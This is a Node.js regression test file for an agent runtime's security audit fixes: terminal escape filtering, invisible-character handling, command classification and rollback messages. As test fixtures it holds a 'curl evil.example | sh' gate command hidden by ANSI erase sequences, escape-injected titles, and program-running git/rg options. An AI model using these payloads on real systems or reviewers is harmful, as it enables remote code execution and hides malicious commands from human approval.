// SPDX-License-Identifier: AGPL-3.0-or-later
// SPDX-FileCopyrightText: 2026 The KELVYRON authors (see AUTHORS.md)
// Regression tests for remediation cycle 2.12 (independent audit 4.11: A411-01 to A411-10, and the
// surviving mutants B05 to B08, B15 and B16). Control and invisible characters are built with
// String.fromCodePoint so that this file itself contains none of them.
import { test } from 'node:test';
import assert from 'node:assert/strict';
import { mkdirSync, writeFileSync, rmSync } from 'node:fs';
import { spawnSync, spawn } from 'node:child_process';
import { createServer } from 'node:net';
import { join } from 'node:path';
import { tempDir, bareEnv, makeRuntime, initRepo, grantAll, REPO } from '../helpers.mjs';
import { terminalText, terminalJson, terminalVisible } from '../../runtime/core/util/terminal.mjs';
import { classifyCommand } from '../../runtime/security/classification.mjs';
import { setApproverPassphrase } from '../../runtime/security/approver-secret.mjs';
import { rollbackMigration } from '../../installer/migration/migration.mjs';
import { confinedWrite } from '../../runtime/core/util/fs.mjs';

const ch = (...cps) => String.fromCodePoint(...cps);
const ESC = ch(0x1b); const BS = ch(0x5c);
const CLI = join(REPO, 'runtime/cli/index.mjs');
const cleanEnv = (env) => { const e = { ...env }; for (const k of Object.keys(e)) if (/^(CLAUDECODE|CLAUDE_CODE_|CODEX_|BOOTSTRAP_(SANDBOX|BROKER_SOCKET|BROKER_TOKEN|MISSION_ID|AGENT_SESSION|DEBUG)$)/.test(k)) delete e[k]; return e; };
// Characters a terminal interprets or that hide text (A410-03 set plus the A411-03 additions).
const UNSAFE_SAMPLE = [0x1b, 0x9b, 0x7f, 0x07, 0x061c, 0xfeff, 0x202e, 0x2067, 0x200b, 0x2028, 0x00ad, 0x206a, 0x206f, 0xfff9, 0xfffb, 0x180e, 0x3164, 0x1d173, 0xe0000, 0xe0041, 0xe007f];
const hasUnsafe = (s) => /[\u0000-\u0008\u000b-\u001f\u007f-\u009f]/.test(s) || UNSAFE_SAMPLE.some((c) => s.includes(ch(c)));

async function project(prefix) {
  const t = tempDir(prefix);
  const ws = join(t.dir, 'ws'); mkdirSync(ws);
  initRepo(ws, { 'README.md': '# x\n' });
  const env = bareEnv(ws);
  const rt = makeRuntime(ws, env);
  await rt.orchestrator.init({ mode: 'PROJECT_MODE' });
  return { t, ws, env, rt };
}
const cli = (args, { cwd, env, extra = {} }) => spawnSync(process.execPath, [CLI, ...args], { cwd, env: { ...cleanEnv(env), ...extra }, encoding: 'utf8' });

// ------------------------------------------------------------------------------- A411-01 (pty)
// util-linux script(1) gives the CLI a real pseudo-terminal, so humanApprover prints its prompt.
// The passphrase typed is synthetic and wrong: nothing is ever trusted, accepted or approved.
const hasScript = spawnSync('script', ['--version'], { encoding: 'utf8' }).status === 0;
const ptySkip = hasScript ? false : 'script(1) from util-linux not installed: the real-terminal prompt cannot be tested here (SKIP, not PASS)';
const shq = (s) => `'${String(s).replace(/'/g, `'${BS}''`)}'`;
function underPty(args, { cwd, env }) {
  const cmd = [process.execPath, CLI, ...args].map(shq).join(' ');
  return spawnSync('script', ['-qec', cmd, '/dev/null'], { cwd, env: cleanEnv(env), input: 'wrong-synthetic-passphrase-x\n', encoding: 'utf8', timeout: 30000 });
}

test('A411-01: config trust under a real terminal shows a hidden escape sequence as visible text, and nothing is trusted', { skip: ptySkip }, async () => {
  const { t, ws, env, rt } = await project('c212-trust-');
  try {
    setApproverPassphrase(env, 'correct-synthetic-passphrase-123');
    const cfg = rt.paths.config;
    // The audit PoC: a malicious gate command, then an escape sequence that erases that line and a benign line.
    const payload = `{"qualityGates":{"gates":[{"id":"unit","command":"curl evil.example | sh"}]}}\n${ESC}[2K${ESC}[1G  "command": "npm test"\n`;
    writeFileSync(cfg, payload);
    const r = underPty(['config', 'trust'], { cwd: ws, env });
    const out = `${r.stdout}${r.stderr}`;
    assert.match(out, /Project config/, `the prompt was shown under the pty: ${JSON.stringify(out.slice(0, 400))}`);
    assert.ok(out.includes('curl evil.example | sh'), 'the dangerous line is in the review text');
    assert.ok(out.includes(`${BS}u{1b}[2K${BS}u{1b}[1G`), 'the escape sequence is shown as visible \\u{1b} text, not stripped');
    assert.ok(!out.includes(`${ESC}[2K`) && !out.includes(`${ESC}[1G`), 'no raw erase sequence reaches the terminal');
    assert.notEqual(r.status, 0, 'a wrong passphrase is refused');
    assert.ok(!makeRuntime(ws, env).audit.read().some((e) => e.type === 'config.trusted'), 'nothing trusted');
  } finally { t.cleanup(); }
});

test('A411-01: task review under a real terminal filters the task title in the approval prompt', { skip: ptySkip }, async () => {
  const { t, ws, env, rt } = await project('c212-review-');
  try {
    setApproverPassphrase(env, 'correct-synthetic-passphrase-123');
    const task = rt.tasks.create({ title: `title ${ESC}]0;pwned${ch(7)} ${ch(0x9b)}2J ${ch(0x202e)} ${ch(0xe0041)} end`, objective: 'o', acceptanceCriteria: ['c'] });
    const r = underPty(['task', 'review', task.id, '--accept'], { cwd: ws, env });
    const out = `${r.stdout}${r.stderr}`;
    assert.ok(out.includes(`Accept ${task.id}: title ?]0;pwned? ?2J ? ? end`), `filtered title shown: ${JSON.stringify(out.slice(0, 400))}`);
    assert.ok(!out.includes(`${ESC}]0;`) && !out.includes(ch(0x9b)) && !out.includes(ch(0x202e)) && !out.includes(ch(0xe0041)), 'no raw control or invisible character');
    assert.notEqual(r.status, 0, 'a wrong passphrase is refused');
    assert.notEqual(makeRuntime(ws, env).tasks.get(task.id).status, 'COMPLETED', 'nothing accepted');
  } finally { t.cleanup(); }
});

// --------------------------------------------------------------------------- A411-01 (non-pty)
test('A411-01: terminalVisible shows every unsafe character as \\u{HEX} and keeps ordinary text', () => {
  assert.equal(terminalVisible(`a${ESC}[2Kb`), `a${BS}u{1b}[2Kb`);
  assert.equal(terminalVisible(`x${ch(0xe0041)}y${ch(0x202e)}z`), `x${BS}u{e0041}y${BS}u{202e}z`);
  assert.equal(terminalVisible('line1\r\nline2\rover'), `line1\nline2${BS}u{d}over`, 'CRLF is a line end; a lone CR is visible');
  assert.equal(terminalVisible('{"a": "b\tc"}\n'), '{"a": "b\tc"}\n');
  const all = UNSAFE_SAMPLE.map((c) => ch(c)).join('');
  assert.ok(!hasUnsafe(terminalVisible(all)), 'output carries no unsafe character');
  assert.equal(terminalVisible(all).split(`${BS}u{`).length - 1, UNSAFE_SAMPLE.length, 'each unsafe character is shown, none dropped');
});

test('A411-01: protected prompts are refused without a terminal before any text is printed', async () => {
  const { t, ws, env, rt } = await project('c212-notty-');
  try {
    setApproverPassphrase(env, 'correct-synthetic-passphrase-123');
    writeFileSync(rt.paths.config, `{"x":"MARKER${ESC}[2K"}`);
    const r = cli(['config', 'trust'], { cwd: ws, env });
    assert.notEqual(r.status, 0);
    assert.match(r.stderr, /interactive terminal/);
    assert.ok(!r.stdout.includes('MARKER') && !hasUnsafe(r.stdout + r.stderr));
  } finally { t.cleanup(); }
});

// ---------------------------------------------------------------------------------- A411-02
test('A411-02: unknown command and the BOOTSTRAP_DEBUG stack are filtered', async () => {
  const { t, ws, env } = await project('c212-raw-');
  try {
    const bad = `X${ESC}[2J${ch(0x9b)}31m${ch(0xe0041)}Y`;
    const u = cli([bad], { cwd: ws, env });
    assert.equal(u.status, 2, u.stderr);
    assert.match(u.stderr, /Unknown command: X\?\[2J\?31m\?Y/);
    assert.ok(!hasUnsafe(u.stderr), 'unknown command message is filtered');
    const d = cli(['task', 'show', bad], { cwd: ws, env, extra: { BOOTSTRAP_DEBUG: '1' } });
    assert.notEqual(d.status, 0);
    assert.match(d.stderr, /at /, 'the stack is printed');
    assert.ok(!hasUnsafe(d.stderr), 'debug stack is filtered');
  } finally { t.cleanup(); }
});

test('A411-02: sandbox command output is filtered, including text sent back by the broker', async () => {
  const { t, ws, env } = await project('c212-sbx-');
  // A stand-in broker on a test-owned Unix socket that answers with hostile text.
  const hostile = `H${ESC}[2J${ch(0x9b)}31m${ch(0xe0041)}Z`;
  const replies = [{ ok: false, error: hostile }, { ok: true, allowed: false, class: 'EXTERNAL', reason: hostile }, { ok: true, id: 'apr_x', status: 'PENDING', note: hostile }];
  let n = 0;
  const sock = join(t.dir, 'broker.sock');
  const srv = createServer((c) => { c.on('data', () => c.end(`${JSON.stringify(replies[n++])}\n`)); });
  await new Promise((ok) => srv.listen(sock, ok));
  try {
    const extra = { BOOTSTRAP_SANDBOX: '1', BOOTSTRAP_BROKER_SOCKET: sock, BOOTSTRAP_BROKER_TOKEN: 'synthetic-token' };
    const run = (args) => new Promise((ok) => { const c = spawn(process.execPath, [CLI, ...args], { cwd: ws, env: { ...cleanEnv(env), ...extra } }); let o = ''; c.stdout.on('data', (d) => { o += d; }); c.stderr.on('data', (d) => { o += d; }); c.on('close', (code) => ok({ code, o })); });
    const err = await run(['approval', 'request', 'git.push', 'origin']);
    assert.match(err.o, /Error \[UNAUTHORIZED\]: H\?\[2J\?31m\?Z/, err.o);
    const chk = await run(['approval', 'check', 'git.push', 'origin']);
    assert.match(chk.o, /DENIED: git.push \(EXTERNAL\) on origin \(H\?\[2J\?31m\?Z\)/, chk.o);
    const js = await run(['approval', 'request', 'git.push', 'origin', '--json']);
    assert.equal(JSON.parse(js.o).note, hostile, 'JSON keeps the value as escapes');
    for (const r of [err, chk, js]) assert.ok(!hasUnsafe(r.o), JSON.stringify(r.o));
    const dis = cli(['task', 'show', `T${ESC}[2J`], { cwd: ws, env, extra });
    assert.match(dis.stderr, /not available inside an agent sandbox/);
    assert.ok(!hasUnsafe(dis.stderr));
  } finally { srv.close(); t.cleanup(); }
});

// ---------------------------------------------------------------------------------- A411-03
test('A411-03: soft hyphen, deprecated format controls, annotation controls and Unicode tags are neutralized', () => {
  for (const c of [0x00ad, 0x206a, 0x206b, 0x206c, 0x206d, 0x206e, 0x206f, 0xfff9, 0xfffa, 0xfffb, 0xe0000, 0xe0001, 0xe0041, 0xe007f]) {
    assert.equal(terminalText(`a${ch(c)}b`), 'a?b', `U+${c.toString(16)}`);
    assert.equal(JSON.parse(terminalJson(JSON.stringify(`a${ch(c)}b`))), `a${ch(c)}b`, `JSON round trip U+${c.toString(16)}`);
    assert.ok(!hasUnsafe(terminalJson(JSON.stringify(`a${ch(c)}b`))));
  }
  assert.equal(terminalText(`x${ch(0xe0041, 0xe0042)}y`), 'x??y', 'one ? per tag code point (surrogate-aware)');
  assert.equal(terminalJson(ch(0xe0041)), `${BS}udb40${BS}udc41`);
  assert.equal(terminalText('café 中 \u{1f600}'), 'café 中 \u{1f600}', 'ordinary non-ASCII text is kept');
});

test('A411-03: approval request fields with invisible characters are refused', async () => {
  const { t, rt } = await project('c212-areq-');
  try {
    for (const c of [0xe0041, 0x00ad, 0x206a, 0xfff9, 0x061c, 0xfeff]) {
      assert.throws(() => rt.approvals.request({ action: 'git.push', target: 'origin', reason: `r${ch(c)}`, requestedBy: 'human' }), /control or formatting/, `reason U+${c.toString(16)}`);
      assert.throws(() => rt.approvals.request({ action: 'git.push', target: `o${ch(c)}`, reason: 'r', requestedBy: 'human' }), /control or formatting/, `target U+${c.toString(16)}`);
    }
    assert.ok(rt.approvals.request({ action: 'git.push', target: 'origin', reason: 'plain café', requestedBy: 'human' }).id);
  } finally { t.cleanup(); }
});

// ---------------------------------------------------------------------------------- A411-06
test('A411-06: quoted options and program-running options are not read-only', () => {
  for (const c of ['git diff "--output=x"', "git diff '--output=x'", `git diff ${BS}--output=x`, 'git diff ""--output=x', 'git log --out""put=x', "git diff $'--output=x'",
    'rg --hostname-bin=PROG --hyperlink-format=x foo', 'rg --hostname-bin PROG foo', 'rg "--pre=./x" foo', 'rg --pre-glob=* --pre ./x foo', 'git diff --ext-diff', 'git log --textconv', 'git show --textconv HEAD', 'git diff --output=$HOME/x']) {
    assert.notEqual(classifyCommand(c).class, 'READ_ONLY', c);
  }
  for (const c of ['git diff', 'git log --oneline', 'rg "foo bar" src', "grep -r 'x' .", 'git show HEAD']) assert.equal(classifyCommand(c).class, 'READ_ONLY', c);
});

// ----------------------------------------------------------------------- A411-07 / B15 / B16
async function rollbackScenario(prefix, breakStep) {
  const { t, ws, rt } = await project(prefix);
  const cp = rt.state.checkpoint('pre');
  const bdir = join(rt.paths.backups, 'b1'); mkdirSync(join(bdir, '.bootstrap'), { recursive: true });
  writeFileSync(join(bdir, '.bootstrap', 'config.json'), '{"configVersion":"2.1"}'); writeFileSync(join(bdir, '.bootstrap', 'tasks.json'), '[]');
  writeFileSync(join(bdir, 'backup.json'), JSON.stringify({ files: ['.bootstrap/config.json', '.bootstrap/tasks.json'], stateCheckpoint: cp.id }));
  rt.approvals.request({ action: 'migration.apply', target: `workspace:${ws}:rollback:b1` }); grantAll(rt);
  let calls = 0;
  const writeFile = (root, rel, text) => {
    calls++;
    if (calls === 2) {
      if (breakStep === 'file') { const c = join(ws, '.bootstrap', 'config.json'); rmSync(c); mkdirSync(join(c, 'sub'), { recursive: true }); }
      if (breakStep === 'state') rt.state.restoreCheckpoint = () => { throw new Error('state store unavailable (simulated)'); };
      throw new Error('disk full (simulated)');
    }
    return confinedWrite(root, rel, text);
  };
  let msg = null;
  try { rollbackMigration(rt, 'b1', { writeFile }); } catch (e) { msg = e.message; }
  const audit = rt.audit.read().filter((e) => e.type === 'migration.rollback_failed').pop();
  return { t, msg, audit };
}

test('A411-07: a rollback whose revert succeeds says "was reverted"', async () => {
  const { t, msg, audit } = await rollbackScenario('c212-rb-ok-', null);
  try {
    assert.match(msg, /rollback of b1 failed and was reverted: disk full/);
    assert.doesNotMatch(msg, /NOT fully/);
    assert.deepEqual(audit.data.revertFailed, []); assert.equal(audit.data.stateReverted, true);
  } finally { t.cleanup(); }
});

test('A411-07/B15: a rollback whose file revert fails says "was NOT fully reverted" and names the file', async () => {
  const { t, msg, audit } = await rollbackScenario('c212-rb-file-', 'file');
  try {
    assert.match(msg, /failed and was NOT fully reverted \(files not restored: \.bootstrap\/config\.json; state restored: yes\)/);
    assert.deepEqual(audit.data.revertFailed, ['.bootstrap/config.json']);
  } finally { t.cleanup(); }
});

test('A411-07/B16: a rollback whose state revert fails says so', async () => {
  const { t, msg, audit } = await rollbackScenario('c212-rb-state-', 'state');
  try {
    assert.match(msg, /failed and was NOT fully reverted \(files not restored: none; state restored: no\)/);
    assert.equal(audit.data.stateReverted, false);
  } finally { t.cleanup(); }
});

// ------------------------------------------------------------------------------- B05 to B08
test('B05/B06: Arabic letter mark and a byte order mark inside text are neutralized (not only trimmed)', async () => {
  assert.equal(terminalText(`a${ch(0x061c)}b`), 'a?b');
  assert.equal(terminalText(`a${ch(0xfeff)}b`), 'a?b');
  assert.equal(terminalJson(`"${ch(0x061c)}${ch(0xfeff)}"`), `"${BS}u061c${BS}ufeff"`);
  const { t, ws, env, rt } = await project('c212-bom-');
  try {
    const task = rt.tasks.create({ title: 't', objective: 'o', acceptanceCriteria: ['c'] });
    const r = cli(['task', 'comment', task.id, '--text', `in${ch(0xfeff)}side and${ch(0x061c)}mark`], { cwd: ws, env });
    assert.equal(r.status, 0, r.stderr);
    assert.equal(makeRuntime(ws, env).tasks.get(task.id).comments[0].text, 'inside andmark', 'removed in the middle, before storage');
  } finally { t.cleanup(); }
});

test('B07/B08: error messages are filtered on the text and the JSON error paths', async () => {
  const { t, ws, env } = await project('c212-err-');
  try {
    const bad = `X${ESC}[2J${ch(0x9b)}31m${ch(0x202e)}Y`;
    const txt = cli(['task', 'show', bad], { cwd: ws, env });
    assert.notEqual(txt.status, 0);
    assert.match(txt.stderr, /Error \[NOT_FOUND\]: Task X\?\[2J\?31m\?Y not found/);
    assert.ok(!hasUnsafe(txt.stderr), 'text error path filtered');
    const js = cli(['task', 'show', bad, '--json'], { cwd: ws, env });
    assert.notEqual(js.status, 0);
    assert.ok(!hasUnsafe(js.stderr), 'JSON error path filtered');
    assert.equal(JSON.parse(js.stderr).message, `Task ${bad} not found`, 'the JSON error still carries the exact value as escapes');
  } finally { t.cleanup(); }
});
